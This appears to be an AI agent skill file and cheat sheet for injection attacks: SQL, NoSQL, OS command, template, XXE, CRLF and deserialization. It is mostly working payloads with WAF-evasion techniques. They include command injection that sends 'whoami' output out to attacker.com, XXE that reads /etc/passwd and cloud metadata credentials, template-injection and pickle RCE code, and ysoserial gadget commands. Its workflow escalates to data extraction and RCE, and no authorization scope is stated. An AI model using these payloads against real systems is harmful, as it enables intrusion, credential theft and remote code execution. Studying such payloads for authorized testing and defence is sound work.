---
name: injection-attacks
author: Bulletdev
description: Injection attack techniques (SQLi, NoSQLi, Command Injection, SSTI, XXE, CRLF, Deserialization) with validated bypass methods from AnarCry knowledge base.
---

# Injection Attacks

Comprehensive injection testing skill covering seven injection classes. Use this when you encounter user-controlled input that reaches a backend interpreter - SQL engine, OS shell, template engine, XML parser, HTTP header writer, or deserialization endpoint.

**Trigger conditions:** parameter reflection, database-backed search/filter/sort, file upload accepting XML/SVG/DOCX, template rendering with user data, ping/DNS/URL utilities, serialized objects in cookies or hidden fields, user input reflected in HTTP response headers.

> Deep reference files for each class are in `references/`. Consult them for full payload lists, CVE examples, and false-positive guidance.

---

## 1. SQL Injection (CWE-89) - CRITICAL

**Reference:** `references/sql_injection.md`

### SQLi Detection

Insert `'` in every parameter. Watch for:

- SQL error messages (syntax error, unclosed quotation)
- Different responses between `' AND 1=1-- -` and `' AND 1=2-- -` (boolean)
- Delayed response with `' AND SLEEP(5)-- -` (time-based)
- `ORDER BY` increments causing errors (column count enumeration)

### SQLi Key Bypass Payloads

```sql
-- WAF inline comment bypass
' UN/**/ION SEL/**/ECT NULL-- -
'/*!50000UNION*/ /*!50000SELECT*/ NULL-- -

-- Whitespace alternatives
' UNION%0ASELECT NULL-- -
'%09UNION%09SELECT%09NULL-- -
'/**/OR/**/1=1-- -

-- Double encoding
%2527%2520OR%25201%253D1-- -

-- Case mutation
' uNiOn SeLeCt NULL-- -

-- Time-based per DBMS
MySQL:    0'XOR(if(now()=sysdate(),sleep(5),0))XOR'Z
Postgres: ';SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
MSSQL:    ';WAITFOR DELAY '0:0:5'--
Oracle:   ' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -
```

### SQLi Validation Steps

1. Confirm injection with boolean differential (`1=1` vs `1=2`).
2. Identify DBMS via error messages or version functions (`@@version`, `version()`, `v$version`).
3. Enumerate columns with `ORDER BY` or `UNION SELECT NULL` increments.
4. Extract data: `information_schema.tables` / `information_schema.columns` (MySQL/Postgres), `sys.tables` (MSSQL).
5. For blind: use `SUBSTR()` + boolean or time-based character extraction.
6. Check escalation: `FILE` privilege (MySQL), `xp_cmdshell` (MSSQL), `COPY TO PROGRAM` (Postgres).

### High-Value Targets

Parameters: `id`, `q`, `search`, `sort`, `order`, `filter`, `category`, `page`, `limit`, `report`, `date`, `status`.
Paths: `/api/*`, `/login`, `/search`, `/products`, `/reports`, `/admin`, `/graphql`, `/export`.

---

## 2. NoSQL Injection (CWE-943) - CRITICAL

**Reference:** `references/nosql_injection.md`

### NoSQLi Detection

Look for MongoDB/CouchDB indicators: `X-Powered-By: Express`, `mongoose`/`MongoClient` in errors. Test operator injection:

```text
# Query parameter injection
username[$ne]=&password[$ne]=
username[$regex]=.*&password[$regex]=.*

# JSON body auth bypass
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": "admin", "password": {"$gt": ""}}
```

### NoSQLi Key Bypass Payloads

```json
// $where JS execution (time-based)
{"$where": "sleep(5000)"}
{"$where": "this.password.match(/.*/)"}

// $regex blind extraction
{"username": {"$eq": "admin"}, "password": {"$regex": "^a"}}
{"username": {"$eq": "admin"}, "password": {"$regex": "^ab"}}

// $in enumeration
{"username":{"$in":["Admin","admin","root"]},"password":{"$gt":""}}
```

### NoSQLi Validation Steps

1. Test `[$ne]=` on each parameter; compare response with normal value.
2. Send malformed operators (`{"$invalid": 1}`) to trigger `MongoError`/`CastError`.
3. Confirm blind with `$regex` prefix iteration (character by character).
4. Test `$where` with `sleep(5000)` for time-based confirmation.
5. For auth bypass: compare login with `{"$ne": ""}` vs invalid credentials.

---

## 3. OS Command Injection (CWE-78) - CRITICAL

**Reference:** `references/command_injection.md`

### CMDi Detection

Target: host/IP fields, URL processors, filename handlers, DNS lookups, ping utilities, PDF generators, image converters.

```bash
# Basic separators
; id
| id
|| id
& id
&& id
`id`
$(id)
%0aid
```

### CMDi Key Bypass Payloads

```bash
# IFS space bypass
cat$IFS/etc/passwd
cat${IFS}/etc/passwd
{cat,/etc/passwd}

# Quote insertion bypass
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd

# Glob bypass (no command name)
/???/??t /etc/passwd

# Subshell
$(printf 'id')

# Blind/OOB
; curl http://attacker.com/$(whoami)
; nslookup $(whoami).attacker.com
```

### CMDi Validation Steps

1. Test time-based: `; sleep 5` or `$(sleep 5)` and measure response delay.
2. Test OOB: DNS exfiltration with `nslookup $(whoami).collaborator.net`.
3. If echo-back exists, confirm with `id` or `whoami` in response.
4. Try all separator variants - different shells parse differently.
5. On Windows: `& ping -n 5 127.0.0.1`, `| type C:\Windows\win.ini`.

---

## 4. Server-Side Template Injection (CWE-94) - CRITICAL

**Reference:** `references/ssti.md`

### SSTI Detection

Inject math expressions in reflected fields:

```text
{{7*7}}     -> 49 = Jinja2/Twig/Angular
${7*7}      -> 49 = FreeMarker/Thymeleaf/Velocity
#{7*7}      -> 49 = Thymeleaf
<%= 7*7 %>  -> 49 = ERB/EJS
{{7*'7'}}   -> 7777777 = Jinja2 (string repeat confirms engine)
```

### SSTI Key Bypass Payloads

```python
# Jinja2 (Python) - RCE
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}

# Jinja2 - sandbox escape via subclass enumeration
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

```java
// FreeMarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

// Thymeleaf / Spring EL
${T(java.lang.Runtime).getRuntime().exec('id')}
[[${T(java.lang.Runtime).getRuntime().exec('id')}]]

// Velocity
#set($x='')#set($rt=$x.class.forName('java.lang.Runtime'))#set($ex=$rt.getRuntime().exec('id'))
```

```php
// Twig (PHP)
{{['id']|filter('system')}}
{{['id',0]|sort('system')}}
```

```ruby
# ERB (Ruby)
<%= system('id') %>
<%= `id` %>
```

### SSTI Validation Steps

1. Start with `{{7*7}}` and `${7*7}` to detect template processing.
2. Use `{{7*'7'}}` to differentiate Jinja2 (returns `7777777`) from Twig (returns `49`).
3. Enumerate engine via error messages or fingerprints.
4. Escalate: info disclosure first (`{{config.items()}}`, `{{request}}`), then RCE.
5. For blind: use time-based (`{{ ''.__class__.__mro__[1].__subclasses__()[X]('sleep 5') }}`) or OOB DNS.

---

## 5. XML External Entity Injection (CWE-611) - HIGH

**Reference:** `references/xxe.md`

### XXE Detection

Target: XML uploads, SOAP endpoints, SVG processing, DOCX/XLSX import, RSS feeds, SAML, any `Content-Type: application/xml`.

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<foo>&xxe;</foo>
```

### XXE Key Bypass Payloads

```xml
<!-- PHP filter for source code -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">
]>

<!-- SSRF to cloud metadata -->
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>

<!-- Blind XXE via external DTD -->
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
```

**Bypass vectors:**

- SVG: embed `<!DOCTYPE>` in SVG XML and upload as image
- DOCX/XLSX: inject XXE payload into `word/document.xml` or `[Content_Types].xml`
- SOAP: place `DOCTYPE` before `<soap:Envelope>`
- UTF-16/UTF-7 encoding to bypass keyword filters
- Parameter entities when general entities are blocked

### XXE Validation Steps

1. Send basic XXE with `file:///etc/hostname` - check for file content in response.
2. If no reflection: use blind XXE with external DTD + HTTP callback.
3. For SSRF: target `http://169.254.169.254/` (AWS), `http://metadata.google.internal/` (GCP).
4. Test `expect://id` on PHP targets with expect extension.
5. Try embedded XXE in file uploads (SVG, DOCX, XLSX).

---

## 6. CRLF Injection / HTTP Response Splitting (CWE-113) - MEDIUM

**Reference:** `references/crlf_injection.md`

### CRLF Detection

Target: redirect parameters, `Location` header values, any input reflected in HTTP response headers.

```http
?url=https://example.com%0d%0aSet-Cookie:admin=true
?next=/home%0d%0aContent-Length:0
```

### CRLF Key Bypass Payloads

```html
# Basic
%0d%0a
%0a
%0d

# Double encoding
%250d%250a
%25250d%25250a

# Unicode line separators
%E5%98%8A%E5%98%8D
%C0%8D%C0%8A

# Hash prefix
%23%0D%0A

# Unicode escape
%u000A
%u000D

# Response splitting for XSS
?q=x%0d%0a%0d%0a<script>alert(document.domain)</script>
```

### CRLF Validation Steps

1. Inject `%0d%0aX-Test:injected` in URL parameters and check response headers.
2. If reflected: escalate to `Set-Cookie` injection or response splitting.
3. Try header injection via `User-Agent`, `Referer`, `X-Forwarded-Host`.
4. Test double-encoded variants when single encoding is filtered.

---

## 7. Insecure Deserialization (CWE-502) - CRITICAL

**Reference:** `references/insecure_deserialization.md`

### Deser Detection

Look for serialization magic bytes:

- **Java:** `rO0AB` (Base64) or `0xACED0005` (hex) in cookies/params
- **PHP:** `O:` prefix in cookies or hidden fields
- **Python:** `gASV` (pickle) in cookies/params
- **.NET:** `__VIEWSTATE` in hidden form fields

Framework endpoints:

- `/invoker/JMXInvokerServlet` (JBoss)
- `/wls-wsat/CoordinatorPortType` (WebLogic)
- `/jenkins/script` (Jenkins)
- `/_async/AsyncResponseService` (WebLogic)

### Deser Key Bypass Payloads

```bash
# Java - ysoserial gadget chains
java -jar ysoserial.jar CommonsCollections1 'whoami' | base64
java -jar ysoserial.jar URLDNS 'http://collaborator.net'  # DNS-only confirmation

# PHP - phpggc
phpggc Laravel/RCE1 system id
phpggc Monolog/RCE1 system whoami

# .NET - ViewState (machineKey leaked)
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami"
```

```python
# Python pickle RCE
import pickle, base64, os
class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(Exploit())))
```

### Deser Validation Steps

1. Decode Base64 cookies/params and check for magic bytes.
2. Send malformed serialized object - watch for `InvalidClassException`, `unserialize(): Error`.
3. Use URLDNS gadget (Java) for DNS-only confirmation without needing RCE.
4. Test time-based: `Thread.sleep(5000)` (Java), `sleep(5)` (PHP).
5. For .NET: check if ViewState has MAC validation disabled by modifying and resubmitting.
6. Check `Content-Type` headers for `application/x-java-serialized-object`.

---

## General WAF Evasion for Injection Payloads

When WAF blocks injection attempts, apply these universal techniques in order:

1. **Case mutation:** `SeLeCt`, `UnIoN`, `ScRiPt`
2. **Double encoding:** `%2527` instead of `%27`
3. **Comment insertion:** `UN/**/ION`, `SEL/**/ECT`
4. **Whitespace alternatives:** `%09` (tab), `%0a` (newline), `/**/`, `+`
5. **Unicode normalization:** `%u0027` for `'`, `%u003c` for `<`
6. **Null bytes:** `%00` to truncate at WAF but not at application
7. **Chunked transfer encoding:** split payload across chunks
8. **HTTP method override:** `X-HTTP-Method-Override: PUT` with POST body
9. **Parameter pollution:** `?id=1&id=' OR 1=1--` (some WAFs check only the first value)

---

## Workflow

1. **Map inputs:** enumerate all parameters, headers, cookies, file uploads that reach a backend interpreter.
2. **Fingerprint stack:** identify DBMS, framework, template engine, XML parser from errors and headers.
3. **Probe:** start with least-invasive detection payloads for the most likely injection class.
4. **Confirm:** use boolean differential, time-based, or OOB to validate - never assume from a single response.
5. **Bypass WAF:** if initial probes are blocked, apply evasion techniques from general list above.
6. **Escalate:** move from detection to data extraction or RCE using validated techniques.
7. **Document:** record exact payload, response differential, and affected parameter with evidence.
